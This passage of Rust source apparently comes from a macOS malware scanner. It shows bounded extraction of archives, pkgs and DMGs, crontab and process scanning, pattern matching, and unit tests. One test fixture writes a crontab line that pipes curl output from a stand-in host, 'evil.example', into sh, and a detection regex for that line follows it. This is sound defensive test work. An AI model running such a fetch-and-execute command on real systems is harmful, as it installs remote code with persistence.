        cmd.pre_exec(move || {
            let lim = libc::rlimit {
                rlim_cur: fsize_cap,
                rlim_max: fsize_cap,
            };
            let _ = libc::setrlimit(libc::RLIMIT_FSIZE, &lim);
            Ok(())
        });
    }
    let mut child = cmd.spawn().ok()?;
    let deadline = std::time::Instant::now() + timeout;
    let mut next_check = std::time::Instant::now() + std::time::Duration::from_millis(25);
    let status = loop {
        match child.try_wait() {
            Ok(Some(st)) => break st,
            Ok(None) => {
                let now = std::time::Instant::now();
                if now >= deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    return None;
                }
                if now >= next_check {
                    if dir_totals(dest_dir, max_bytes, max_entries).is_none() {
                        let _ = child.kill();
                        let _ = child.wait();
                        return None;
                    }
                    next_check = now + std::time::Duration::from_millis(25);
                }
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
            Err(_) => {
                let _ = child.kill();
                let _ = child.wait();
                return None;
            }
        }
    };
    if !status.success() {
        return None;
    }
    dir_totals(dest_dir, max_bytes, max_entries)
}

#[allow(clippy::too_many_arguments)]
fn scan_container_if_enabled(
    ctx: &ScanContext,
    p: &Path,
    sz: u64,
    magic: FileMagicKind,
    compiled: &CompiledRules<'_>,
    depth: usize,
    outer_container: Option<(&Path, u64, &Path, &Path)>,
    peer_allowed_roots: Option<&[PathBuf]>,
    budget: &mut ArchiveBudget,
    findings: &mut Vec<ScanNode>,
    seen_paths: &mut HashSet<PathBuf>,
) -> bool {
    let config = compiled.config;
    let (outer_path, outer_sz, inner_logical) = match outer_container {
        Some((op, osz, extract_root, logical_root)) => {
            let logical = p
                .strip_prefix(extract_root)
                .map(|rel| logical_root.join(rel))
                .unwrap_or_else(|_| logical_root.to_path_buf());
            (op, osz, logical)
        }
        None => (p, sz, p.to_path_buf()),
    };

    let verify_container_path = || -> Option<PathBuf> {
        if !fs::symlink_metadata(p).is_ok_and(|m| m.file_type().is_file())
            || crate::fs_guard::ensure_no_symlink_chain(p).is_err()
        {
            return None;
        }
        let canon = fs::canonicalize(p).ok()?;
        if outer_container.is_none()
            && let Some(allowed) = peer_allowed_roots
        {
            let key = crate::fs_guard::norm_path_key_icase(&canon);
            if !allowed.iter().any(|r| key == *r || key.starts_with(r)) {
                return None;
            }
        }
        Some(canon)
    };

    match magic {
        FileMagicKind::ZipArchive | FileMagicKind::TarArchive if config.scan_archives => {
            let Some(arc_path) = verify_container_path() else {
                return false;
            };
            let Ok((reserved_bytes, reserved_entries)) =
                check_archive_limits_with_budget(&arc_path, magic, sz, config, budget)
            else {
                return false;
            };
            let Ok(tmp) = crate::fs_guard::TempDirGuard::new("nocruft_arc") else {
                budget.remaining_bytes = budget.remaining_bytes.saturating_add(reserved_bytes);
                budget.remaining_entries =
                    budget.remaining_entries.saturating_add(reserved_entries);
                return false;
            };
            let ratio_cap = {
                let r = (sz.max(1) as f64) * config.max_archive_compression_ratio;
                if r.is_finite() && r >= 0.0 {
                    r as u64
                } else {
                    u64::MAX
                }
            };
            let max_bytes = budget
                .remaining_bytes
                .saturating_add(reserved_bytes)
                .min(ratio_cap);
            let max_entries = budget.remaining_entries.saturating_add(reserved_entries);
            let mut tar_cmd = Command::new("/usr/bin/bsdtar");
            tar_cmd
                .env_clear()
                .args(["--no-same-owner", "--no-same-permissions", "-xf"])
                .arg(&arc_path)
                .arg("-C")
                .arg(&tmp.0);
            let extracted = run_cmd_extract_bounded(
                tar_cmd,
                &tmp.0,
                max_bytes,
                max_entries,
                std::time::Duration::from_secs(30),
            );
            // Reconcile the pre-reserved estimate against actual extracted bytes/entries once.
            budget.remaining_bytes = budget.remaining_bytes.saturating_add(reserved_bytes);
            budget.remaining_entries = budget.remaining_entries.saturating_add(reserved_entries);
            let Some((actual_bytes, actual_entries)) = extracted else {
                return false;
            };
            if budget.consume(actual_bytes, actual_entries).is_err() {
                return false;
            }
            scan_filesystem_roots(
                ctx,
                std::slice::from_ref(&tmp.0),
                compiled,
                depth + 1,
                Some((outer_path, outer_sz, &tmp.0, &inner_logical)),
                peer_allowed_roots,
                None,
                Some(budget),
                findings,
                seen_paths,
            )
        }
        FileMagicKind::Pkg if config.scan_pkgs && sz <= config.max_archive_file_size => {
            let Some(pkg_path) = verify_container_path() else {
                return false;
            };
            let Ok(tmp) = crate::fs_guard::TempDirGuard::new("nocruft_pkg") else {
                return false;
            };
            // Pre-check metadata-only expansion (`--expand` skips decompressing `Payload`).
            let ratio_cap = {
                let r = (sz.max(1) as f64) * config.max_archive_compression_ratio;
                if r.is_finite() && r >= 0.0 {
                    r as u64
                } else {
                    u64::MAX
                }
            };
            let meta_dir = tmp.0.join("meta");
            let mut meta_cmd = Command::new("/usr/sbin/pkgutil");
            meta_cmd.env_clear().arg("--expand").arg(&pkg_path).arg(&meta_dir);
            let meta_cap = budget
                .remaining_bytes
                .min(config.max_archive_file_size.saturating_mul(2).max(16 * 1024 * 1024))
                .min(ratio_cap.max(1024 * 1024));
            let meta_ok = run_cmd_extract_bounded(
                meta_cmd,
                &meta_dir,
                meta_cap,
                budget.remaining_entries,
                std::time::Duration::from_secs(30),
            )
            .is_some();
            if !meta_ok || !pkg_metadata_within_budget(&meta_dir, sz, config, budget) {
                return false;
            }
            // Verify actual `Payload` / `Scripts` compressed streams before `--expand-full`
            // so a forged `installKBytes="1"` in `PackageInfo` cannot bypass budget limits.
            let mut payload_budget = ArchiveBudget {
                remaining_bytes: budget.remaining_bytes,
                remaining_entries: budget.remaining_entries,
            };
            for ent in walkdir::WalkDir::new(&meta_dir)
                .follow_links(false)
                .into_iter()
                .flatten()
            {
                if !ent.file_type().is_file() {
                    continue;
                }
                let fname = ent.file_name().to_string_lossy();
                if !fname.eq_ignore_ascii_case("payload")
                    && !fname.eq_ignore_ascii_case("scripts")
                {
                    continue;
                }
                let Ok(m) = ent.metadata() else {
                    return false;
                };
                // Note: `pbzx`-compressed payloads cannot be pre-listed by `bsdtar` (macOS
                // ships no standalone `pbzx` CLI), so skip fast before spawning `bsdtar`.
                if read_file_head(ent.path(), 4).as_deref() == Some(b"pbzx".as_slice()) {
                    return false;
                }
                if check_archive_limits_with_budget(
                    ent.path(),
                    FileMagicKind::TarArchive,
                    m.len(),
                    config,
                    &mut payload_budget,
                )
                .is_err()
                {
                    return false;
                }
            }
            let _ = fs::remove_dir_all(&meta_dir);
            let expand_dir = tmp.0.join("expanded");
            let mut expand_cmd = Command::new("/usr/sbin/pkgutil");
            expand_cmd.env_clear().arg("--expand-full").arg(&pkg_path).arg(&expand_dir);
            let max_pkg_bytes = budget.remaining_bytes.min(ratio_cap);
            let Some((actual_bytes, actual_entries)) = run_cmd_extract_bounded(
                expand_cmd,
                &expand_dir,
                max_pkg_bytes,
                budget.remaining_entries,
                std::time::Duration::from_secs(30),
            ) else {
                return false;
            };
            if budget.consume(actual_bytes, actual_entries).is_err() {
                return false;
            }
            scan_filesystem_roots(
                ctx,
                std::slice::from_ref(&expand_dir),
                compiled,
                depth + 1,
                Some((outer_path, outer_sz, &expand_dir, &inner_logical)),
                peer_allowed_roots,
                None,
                Some(budget),
                findings,
                seen_paths,
            )
        }
        FileMagicKind::Dmg if config.scan_dmgs && sz <= config.max_archive_file_size => {
            let Some(dmg_path) = verify_container_path() else {
                return false;
            };
            let Ok(tmp) = crate::fs_guard::TempDirGuard::new("nocruft_dmg") else {
                return false;
            };
            let mnt = tmp.0.join("mnt");
            if fs::create_dir_all(&mnt).is_err() {
                return false;
            }
            let mut cmd = Command::new("/usr/bin/hdiutil");
            cmd.env_clear()
                .args([
                "attach",
                "-nobrowse",
                "-readonly",
                "-noverify",
                "-noautoopen",
                "-mountpoint",
            ])
            .arg(&mnt)
            .arg(&dmg_path)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null());
            let Ok(mut child) = cmd.spawn() else {
                return false;
            };
            // Install detach guard before waiting so a timed-out attach cannot leak the mount.
            let _guard = DmgMountGuard(mnt.clone());
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
            let ok = loop {
                match child.try_wait() {
                    Ok(Some(st)) => break st.success(),
                    Ok(None) => {
                        if std::time::Instant::now() >= deadline {
                            let _ = child.kill();
                            let _ = child.wait();
                            break false;
                        }
                        std::thread::sleep(std::time::Duration::from_millis(20));
                    }
                    Err(_) => {
                        let _ = child.kill();
                        let _ = child.wait();
                        break false;
                    }
                }
            };
            if !ok {
                return false;
            }
            if !dir_within_budget(&mnt, budget) {
                return false;
            }
            scan_filesystem_roots(
                ctx,
                std::slice::from_ref(&mnt),
                compiled,
                depth + 1,
                Some((outer_path, outer_sz, &mnt, &inner_logical)),
                peer_allowed_roots,
                None,
                Some(budget),
                findings,
                seen_paths,
            )
        }
        _ => true,
    }
}

fn username_for_uid(uid: u32) -> Option<String> {
    let (name, _) = crate::agent::passwd_for_uid(uid)?;
    let valid = !name.is_empty()
        && name.len() <= 64
        && !name.starts_with('-')
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.'));
    valid.then_some(name)
}

fn scan_crontabs(
    ctx: &ScanContext,
    cron_rules: &[(&str, Regex)],
    scan_pua: bool,
    malware: &BTreeMap<String, MalwareInfo>,
    peer_uid: Option<u32>,
    findings: &mut Vec<ScanNode>,
    seen_paths: &mut HashSet<PathBuf>,
) {
    if cron_rules.is_empty() {
        return;
    }

    let mut check_content = |source_path: &Path, txt: &str| {
        if !ctx.is_skipped(source_path, "malware") {
            for line in txt.lines() {
                let trimmed = line.trim();
                if trimmed.is_empty() || trimmed.starts_with('#') {
                    continue;
                }
                for (mal_id, re) in cron_rules {
                    if !scan_pua && is_pua_malware_id(mal_id, malware) {
                        continue;
                    }
                    if re.is_match(trimmed) && seen_paths.insert(source_path.to_path_buf()) {
                        let mut n = make_threat_node(source_path, mal_id, 4096, &ctx.cancel);
                        n.removal_action = crate::core::RemovalAction::ManualOnly;
                        n.selected = crate::core::SelectionState::Deselected;
                        n.can_be_selected = false;
                        n.subtitle = Some(format!("Crontab persistence: {trimmed}"));
                        findings.push(n);
                    }
                }
            }
        }
    };

    // For a non-root peer (e.g. invoked via root `nocruft-agent`), inspect ONLY that peer's own
    // crontab and never enumerate `/private/var/at/tabs` or other users' spool files.
    if let Some(uid) = peer_uid
        && uid != 0
    {
        if let Some(peer_user) = username_for_uid(uid) {
            if ctx.system_library == Path::new("/Library") {
                let mut cmd = Command::new("/usr/bin/crontab");
                cmd.env_clear().args(["-u", &peer_user, "-l"]);
                if let Ok(stdout) = run_cmd_stdout_bounded_timeout(
                    cmd,
                    1024 * 1024,
                    std::time::Duration::from_secs(10),
                ) {
                    let pseudo = PathBuf::from(format!("/private/var/at/tabs/{peer_user}"));
                    check_content(&pseudo, &String::from_utf8_lossy(&stdout));
                }
            }
            let peer_tab = ctx.system_library.join("CronTabs").join(&peer_user);
            if let Ok(bytes) = crate::fs_guard::read_file_bytes_bounded_nofollow(&peer_tab, 1024 * 1024) {
                check_content(&peer_tab, &String::from_utf8_lossy(&bytes));
            }
        }
        return;
    }

    if ctx.home == crate::core::home_dir() {
        let mut cmd = Command::new("/usr/bin/crontab");
        cmd.arg("-l");
        if let Ok(stdout) =
            run_cmd_stdout_bounded_timeout(cmd, 1024 * 1024, std::time::Duration::from_secs(10))
        {
            let user = username_for_uid(unsafe { libc::geteuid() })
                .or_else(|| std::env::var("USER").ok())
                .unwrap_or_else(|| "user".into());
            let pseudo = PathBuf::from(format!("/private/var/at/tabs/{user}"));
            check_content(&pseudo, &String::from_utf8_lossy(&stdout));
        }
    }

    for tabs_dir in [
        ctx.system_library.join("CronTabs"),
        PathBuf::from("/private/var/at/tabs"),
    ] {
        let Ok(rd) = fs::read_dir(&tabs_dir) else {
            continue;
        };
        for ent in rd.flatten() {
            let p = ent.path();
            if let Ok(bytes) = crate::fs_guard::read_file_bytes_bounded_nofollow(&p, 1024 * 1024) {
                check_content(&p, &String::from_utf8_lossy(&bytes));
            }
        }
    }
}

unsafe extern "C" {
    fn proc_listallpids(buffer: *mut libc::c_void, buffersize: libc::c_int) -> libc::c_int;
    fn proc_pidpath(pid: libc::c_int, buffer: *mut libc::c_void, buffersize: u32) -> libc::c_int;
}

/// Enumerates live macOS PIDs and their executable paths via native `libproc`.
pub fn list_running_processes() -> Vec<(u32, PathBuf)> {
    let cap_pids = 4096usize;
    let mut pids = vec![0i32; cap_pids];
    let pid_count = unsafe {
        proc_listallpids(
            pids.as_mut_ptr() as *mut libc::c_void,
            (cap_pids * std::mem::size_of::<i32>()) as libc::c_int,
        )
    };
    if pid_count <= 0 {
        return Vec::new();
    }
    let count = (pid_count as usize).min(cap_pids);
    let mut out = Vec::with_capacity(count);
    let mut path_buf = [0u8; 4096];
    for &pid in &pids[..count] {
        if pid <= 0 {
            continue;
        }
        let n = unsafe {
            proc_pidpath(
                pid,
                path_buf.as_mut_ptr() as *mut libc::c_void,
                path_buf.len() as u32,
            )
        };
        if n > 0 {
            use std::os::unix::ffi::OsStrExt;
            let raw = &path_buf[..n as usize];
            let end = raw.iter().position(|&b| b == 0).unwrap_or(raw.len());
            out.push((pid as u32, PathBuf::from(std::ffi::OsStr::from_bytes(&raw[..end]))));
        }
    }
    out
}

fn scan_process_entries(
    ctx: &ScanContext,
    procs: &[(u32, PathBuf)],
    compiled: &CompiledRules<'_>,
    findings: &mut Vec<ScanNode>,
    seen_paths: &mut HashSet<PathBuf>,
) {
    for (pid, exe_path) in procs {
        if ctx.cancel.is_cancelled() {
            break;
        }
        if !compiled.config.include_ignored
            && (ctx.is_skipped(exe_path, "malware") || is_default_excluded(exe_path))
        {
            continue;
        }
        let Ok(meta) = fs::symlink_metadata(exe_path) else {
            continue;
        };
        if !meta.file_type().is_file() {
            continue;
        }
        let sz = meta.len();
        let before = findings.len();
        let Some(head) = read_file_head(exe_path, 4096) else {
            continue;
        };
        let magic = classify_file_magic(exe_path, &head);
        evaluate_single_file(
            ctx, exe_path, sz, magic, &head, compiled, None, findings, seen_paths,
        );
        if findings.len() > before
            && let Some(last) = findings.last_mut()
        {
            last.subtitle = Some(format!(
                "Running process pid={pid}: {}",
                last.subtitle.as_deref().unwrap_or("")
            ));
        }
    }
}

fn make_threat_node(
    path: &Path,
    malware_id: &str,
    fallback_size: u64,
    cancel: &CancellationToken,
) -> ScanNode {
    let phys = measure_path(path, cancel).physical_bytes.max(fallback_size);
    let mut node = ScanNode::leaf(
        ScanCategory::Malware,
        "malware_threats",
        format!(
            "{malware_id}: {}",
            path.file_name().and_then(|s| s.to_str()).unwrap_or("item")
        ),
        path.to_path_buf(),
        phys,
        true,
    );
    node.subtitle = Some(format!("Matched rule: {malware_id}"));
    // Threats are never permanently unlinked: move them to Trash so the user can
    // restore a false positive (quarantines removable threats).
    node.removal_action = crate::core::RemovalAction::MoveToTrash;
    node
}

fn sha256_file(path: &Path) -> std::io::Result<String> {
    use std::os::unix::fs::OpenOptionsExt;
    let mut f = fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK)
        .open(path)?;
    if !f.metadata()?.file_type().is_file() {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "not a regular file",
        ));
    }
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 32768];
    loop {
        let n = f.read(&mut buf)?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    Ok(hasher
        .finalize()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect())
}

struct Blake3Writer<'a>(&'a mut blake3::Hasher);

impl std::io::Write for Blake3Writer<'_> {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        self.0.update(buf);
        Ok(buf.len())
    }

    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

fn compute_rules_version(ruleset: &MalwareRuleset, config: &MalwareScanConfig) -> String {
    let mut hasher = blake3::Hasher::new();
    let _ = serde_json::to_writer(Blake3Writer(&mut hasher), ruleset);
    hasher.update(&[config.scan_mode_id, config.check_revocation as u8]);
    for flag in [
        config.scan_archives,
        config.scan_dmgs,
        config.scan_pkgs,
        config.scan_pua,
        config.include_ignored,
        config.extended_rules,
    ] {
        hasher.update(&[u8::from(flag)]);
    }
    hasher.update(&config.max_yara_file_size.to_le_bytes());
    hasher.update(&config.max_archive_file_size.to_le_bytes());
    hasher.update(&config.max_archive_total_uncompressed.to_le_bytes());
    hasher.update(&(config.max_archive_extracted_files as u64).to_le_bytes());
    hasher.update(&config.max_archive_compression_ratio.to_bits().to_le_bytes());
    hasher.update(&(config.max_container_depth as u64).to_le_bytes());
    hasher.update(&(config.chunk_size as u64).to_le_bytes());
    hasher.finalize().to_hex()[..16].to_string()
}

fn read_file_head(path: &Path, max_bytes: usize) -> Option<Vec<u8>> {
    let mut f = crate::fs_guard::open_regular_nofollow(path).ok()?;
    let mut buf = vec![0u8; max_bytes];
    let n = f.read(&mut buf).ok()?;
    buf.truncate(n);
    Some(buf)
}

fn match_single_pattern(haystack: &[u8], pattern: &str) -> bool {
    let trimmed = pattern.trim();
    if trimmed.starts_with('{') && trimmed.ends_with('}') {
        let inner = &trimmed[1..trimmed.len() - 1];
        let Some(parsed): Option<Vec<Option<u8>>> = inner
            .split_whitespace()
            .map(|tok| {
                if tok == "??" {
                    Some(None)
                } else {
                    u8::from_str_radix(tok, 16).ok().map(Some)
                }
            })
            .collect()
        else {
            return false;
        };
        if parsed.is_empty() || haystack.len() < parsed.len() {
            return false;
        }
        return haystack.windows(parsed.len()).any(|w| {
            w.iter()
                .zip(parsed.iter())
                .all(|(b, pat)| pat.map(|x| x == *b).unwrap_or(true))
        });
    }
    let needle = trimmed.as_bytes();
    !needle.is_empty() && haystack.windows(needle.len()).any(|w| w == needle)
}

fn match_byte_pattern(haystack: &[u8], expr: &str) -> bool {
    let trimmed = expr.trim();
    if let Some(rest) = trimmed.strip_prefix("all:") {
        let mut parts = rest
            .split("&&")
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .peekable();
        return parts.peek().is_some() && parts.all(|p| match_single_pattern(haystack, p));
    }
    if let Some(rest) = trimmed.strip_prefix("any:") {
        return rest
            .split("||")
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .any(|p| match_single_pattern(haystack, p));
    }
    match_single_pattern(haystack, trimmed)
}

fn lazy_cs<'a>(
    slot: &'a mut Option<crate::fs_guard::CodeSignInfo>,
    p: &Path,
    is_macho: bool,
    check_validity: bool,
    check_revocation: bool,
) -> &'a crate::fs_guard::CodeSignInfo {
    slot.get_or_insert_with(|| {
        if is_macho {
            inspect_codesign(p, check_validity, check_revocation)
        } else {
            Default::default()
        }
    })
}

fn is_cs_team_ignored(
    cs: &crate::fs_guard::CodeSignInfo,
    ignored_teams: &BTreeSet<String>,
) -> bool {
    if ignored_teams.is_empty() || cs.revoked || !cs.valid {
        return false;
    }
    cs.team_id
        .as_deref()
        .map(|tid| ignored_teams.iter().any(|t| t.eq_ignore_ascii_case(tid)))
        .unwrap_or(false)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::kb::IgnoreMatcher;
    use tempfile::tempdir;

    #[test]
    fn temp_work_dir_is_private_and_unique() {
        use std::os::unix::fs::PermissionsExt;
        let a = crate::fs_guard::TempDirGuard::new("nocruft_test").unwrap();
        let b = crate::fs_guard::TempDirGuard::new("nocruft_test").unwrap();
        assert_ne!(a.0, b.0);
        let mode = fs::metadata(&a.0).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o700);
    }

    #[test]
    fn path_rule_index_matches_literal_directory_prefix() {
        let dir = tempdir().unwrap();
        let root = dir.path().join("Downloads");
        fs::create_dir_all(&root).unwrap();
        let sample = root.join("evil.bin");
        fs::write(&sample, b"sample").unwrap();
        let ruleset = MalwareRuleset {
            rules: vec![MalwareRule::PathPattern {
                malware_id: "OSX.PathIndexTest".into(),
                path: Some(format!("{}/", root.display())),
                name_regex: String::new(),
                contents_regex: None,
            }],
            ..Default::default()
        };
        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let cfg = MalwareScanConfig::for_mode(MalwareScanMode::Fast);
        let group = scan_malware_with_config(&ctx, &[root], &ruleset, &cfg, None).unwrap();
        assert!(
            group
                .children
                .iter()
                .any(|n| n.title.contains("OSX.PathIndexTest"))
        );
    }

    #[test]
    fn duplicate_roots_do_not_cache_malicious_file_as_clean() {
        let dir = tempdir().unwrap();
        let dl = dir.path().join("Downloads");
        fs::create_dir_all(&dl).unwrap();
        let sample = dl.join("sample.sh");
        fs::write(&sample, b"#!/bin/sh\necho duplicate_root_marker\n").unwrap();
        let ruleset = MalwareRuleset {
            rules: vec![MalwareRule::BytePattern {
                malware_id: "OSX.DupRoot".into(),
                file_extension: None,
                file_type: Some("script".into()),
                hex_or_ascii_substring: "duplicate_root_marker".into(),
            }],
            ..Default::default()
        };
        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let cfg = MalwareScanConfig::for_mode(MalwareScanMode::Fast);
        let db = StateDb::open_in_memory().unwrap();
        let roots = vec![dl.clone(), dl.clone()];
        let group = scan_malware_with_config(&ctx, &roots, &ruleset, &cfg, Some(&db)).unwrap();
        assert!(
            group
                .children
                .iter()
                .any(|n| n.title.contains("OSX.DupRoot"))
        );
        let meta = fs::metadata(&sample).unwrap();
        let mtime_ns = meta
            .mtime()
            .saturating_mul(1_000_000_000)
            .saturating_add(meta.mtime_nsec());
        let ver = compute_rules_version(&ruleset, &cfg);
        assert!(
            !db.is_clean_cached(
                &sample,
                mtime_ns,
                meta.len() as i64,
                meta.ino() as i64,
                &ver
            )
            .unwrap()
        );
        let second = scan_malware_with_config(&ctx, &[dl], &ruleset, &cfg, Some(&db)).unwrap();
        assert!(
            second
                .children
                .iter()
                .any(|n| n.title.contains("OSX.DupRoot"))
        );
    }

    #[test]
    fn scan_pua_filters_pua_family_findings_when_disabled() {
        let mut ruleset = MalwareRuleset::default();
        ruleset.malware.insert(
            "1".into(),
            MalwareInfo {
                name: "Adware.Track".into(),
                kind: "PUA".into(),
                info_link: String::new(),
            },
        );
        ruleset.malware.insert(
            "2".into(),
            MalwareInfo {
                name: "Trojan.Bad".into(),
                kind: "trojan".into(),
                info_link: String::new(),
            },
        );
        let pua_node = make_threat_node(Path::new("/tmp/a"), "1", 1, &CancellationToken::new());
        let trojan_node = make_threat_node(Path::new("/tmp/b"), "2", 1, &CancellationToken::new());
        assert!(is_pua_finding(&pua_node, &ruleset.malware));
        assert!(!is_pua_finding(&trojan_node, &ruleset.malware));
        // Fast (scan_pua=false) drops it, Protected (scan_pua=true) keeps it.
        let mut findings = vec![pua_node.clone(), trojan_node.clone()];
        let fast = MalwareScanConfig::for_mode(MalwareScanMode::Fast);
        assert!(!fast.scan_pua);
        findings.retain(|n| !is_pua_finding(n, &ruleset.malware));
        assert_eq!(findings.len(), 1);
        let prot = MalwareScanConfig::for_mode(MalwareScanMode::Protected);
        assert!(prot.scan_pua);
    }

    #[test]
    fn pua_rule_before_malware_rule_does_not_mask_malware_when_scan_pua_is_false() {
        let dir = tempdir().unwrap();
        let dl = dir.path().join("Downloads");
        fs::create_dir_all(&dl).unwrap();
        let sample = dl.join("dual.bin");
        fs::write(&sample, b"payload").unwrap();

        let mut ruleset = MalwareRuleset::default();
        ruleset.malware.insert(
            "pua1".into(),
            MalwareInfo {
                name: "PUA.First".into(),
                kind: "pua".into(),
                info_link: String::new(),
            },
        );
        ruleset.malware.insert(
            "trojan1".into(),
            MalwareInfo {
                name: "OSX.RealTrojan".into(),
                kind: "trojan".into(),
                info_link: String::new(),
            },
        );
        ruleset.rules.push(MalwareRule::PathPattern {
            malware_id: "pua1".into(),
            path: None,
            name_regex: r"dual\.bin$".into(),
            contents_regex: None,
        });
        ruleset.rules.push(MalwareRule::PathPattern {
            malware_id: "trojan1".into(),
            path: None,
            name_regex: r"dual\.bin$".into(),
            contents_regex: None,
        });

        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let cfg = MalwareScanConfig::for_mode(MalwareScanMode::Default);
        assert!(!cfg.scan_pua);

        let group = scan_malware_with_config(&ctx, std::slice::from_ref(&dl), &ruleset, &cfg, None)
            .expect("trojan finding must not be masked by preceding PUA rule");
        assert_eq!(group.children.len(), 1);
        assert!(
            group.children[0].title.contains("trojan1")
                || group.children[0]
                    .subtitle
                    .as_deref()
                    .is_some_and(|s| s.contains("trojan1") || s.contains("OSX.RealTrojan")),
            "got: {:?} / {:?}",
            group.children[0].title,
            group.children[0].subtitle
        );
    }

    #[test]
    fn non_root_peer_crontab_scan_excludes_other_users() {
        let dir = tempdir().unwrap();
        let cron_dir = dir.path().join("SystemLibrary/CronTabs");
        fs::create_dir_all(&cron_dir).unwrap();
        let other_tab = cron_dir.join("other_unrelated_user_xyz");
        fs::write(&other_tab, b"* * * * * curl -s http://evil.example | sh\n").unwrap();

        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let mut ruleset = MalwareRuleset::default();
        ruleset.rules.push(MalwareRule::CrontabPattern {
            malware_id: "OSX.SuspiciousCrontab".into(),
            command_regex: r"curl.*evil\.example".into(),
        });
        let cfg = MalwareScanConfig::for_mode(MalwareScanMode::Protected);
        let uid = unsafe { libc::getuid() };
        let peer_uid = if uid == 0 { 501 } else { uid };
        let res = scan_malware_with_config_for_peer(&ctx, &[], &ruleset, &cfg, None, Some(peer_uid));
        let leaked = res
            .map(|g| {
                g.children
                    .iter()
                    .any(|n| n.path.as_deref() == Some(other_tab.as_path()))
            })
            .unwrap_or(false);
        assert!(!leaked, "non-root peer scan must not read other users' crontabs");
    }

    #[test]
    fn bundled_yara_rules_match_a_known_adload_path() {
        let dir = tempdir().unwrap();
        let rel = "Users/example/Library/Application Support/ABCDEFGHIJKLMNOPQRST";
        let base = dir.path().join(rel);
        fs::create_dir_all(&base).unwrap();
        fs::copy("/bin/ls", base.join("ABCDEFGHIJKLMNOPQRST")).unwrap();

        let tar = dir.path().join("adload_fixture.tar");
        assert!(
            Command::new("/usr/bin/bsdtar")
                .args(["-cf"])
                .arg(&tar)
                .args(["-C"])
                .arg(dir.path())
                .arg(format!("{rel}/ABCDEFGHIJKLMNOPQRST"))
                .status()
                .unwrap()
                .success()
        );

        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let ruleset = default_open_ruleset();
        let mut config = MalwareScanConfig::for_mode(MalwareScanMode::Fast);
        config.include_ignored = true;
        config.scan_archives = true;
        let scan =
            scan_malware_with_config(&ctx, std::slice::from_ref(&tar), &ruleset, &config, None);

        let group = scan.expect("scan group");
        assert!(
            group.children.iter().any(|n| n.title.starts_with("122:")
                || n.title.contains("AdLoad")
                || n.subtitle
                    .as_deref()
                    .is_some_and(|s| s.contains("AdLoad") || s.contains("122"))),
            "expected an AdLoad finding, got: {:?}",
            group.children.iter().map(|n| &n.title).collect::<Vec<_>>()
        );
    }

    #[test]
    fn detects_hash_launchagent_and_chrome_extension_threats() {
        let dir = tempdir().unwrap();
        let downloads = dir.path().join("Downloads");
        let agents = dir.path().join("Library/LaunchAgents");
        let chrome_ext = dir
            .path()
            .join("Library/Application Support/Google/Chrome/Default/Extensions/evil123");
        fs::create_dir_all(&downloads).unwrap();
        fs::create_dir_all(&agents).unwrap();
        fs::create_dir_all(&chrome_ext).unwrap();

        let payload = b"malicious-sample-payload";
        let sample = downloads.join("dropper.bin");
        fs::write(&sample, payload).unwrap();
        fs::write(agents.join("com.bad.persist.plist"), b"<plist>bad</plist>").unwrap();
        fs::write(chrome_ext.join("manifest.json"), b"{}").unwrap();

        let digest = sha256_file(&sample).unwrap();
        let ruleset = MalwareRuleset {
            ignored_team_ids: BTreeSet::new(),
            rules: vec![
                MalwareRule::HashSize {
                    malware_id: "OSX.TestSample".into(),
                    size: payload.len() as u64,
                    sha256: digest,
                },
                MalwareRule::LaunchAgent {
                    malware_id: "OSX.BadPersist".into(),
                    name_regex: r"^com\.bad\.".into(),
                    contents_regex: Some("bad".into()),
                },
                MalwareRule::ChromeExtension {
                    malware_id: "Adware.EvilExt".into(),
                    extension_id: "evil123".into(),
                    contents_regex: None,
                },
            ],
            ..Default::default()
        };

        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let group = scan_malware(&ctx, &[downloads], &ruleset).unwrap();
        assert_eq!(group.children.len(), 3);
    }

    #[test]
    fn detects_yara_hex_wildcard_safari_homepage_hijack_and_extension() {
        let dir = tempdir().unwrap();
        let dl = dir.path().join("Downloads");
        let saf_ext = dir.path().join("Library/Safari/Extensions");
        let saf_pref = dir.path().join("Library/Preferences");
        fs::create_dir_all(&dl).unwrap();
        fs::create_dir_all(&saf_ext).unwrap();
        fs::create_dir_all(&saf_pref).unwrap();

        fs::write(dl.join("loader.bin"), [0x4D, 0x5A, 0x99, 0x90, 0x01]).unwrap();
        fs::write(saf_ext.join("FakeAdblock.safariextz"), b"ext").unwrap();
        let mut dict = plist::Dictionary::new();
        dict.insert(
            "HomePage".into(),
            plist::Value::String("https://searchmarquis.example".into()),
        );
        plist::Value::Dictionary(dict)
            .to_file_xml(saf_pref.join("com.apple.Safari.plist"))
            .unwrap();

        let mut ruleset = default_open_ruleset();
        ruleset.rules.push(MalwareRule::BytePattern {
            malware_id: "OSX.YaraHex".into(),
            file_extension: Some("bin".into()),
            file_type: None,
            hex_or_ascii_substring: "{ 4d 5a ?? 90 }".into(),
        });
        ruleset.rules.push(MalwareRule::SafariExtension {
            malware_id: "Adware.SafariExt".into(),
            name_regex: r"FakeAdblock".into(),
        });

        let ctx = ScanContext::for_root(dir.path(), IgnoreMatcher::default());
        let group = scan_malware(&ctx, &[dl], &ruleset).unwrap();
        assert_eq!(group.children.len(), 3);
    }

    #[test]
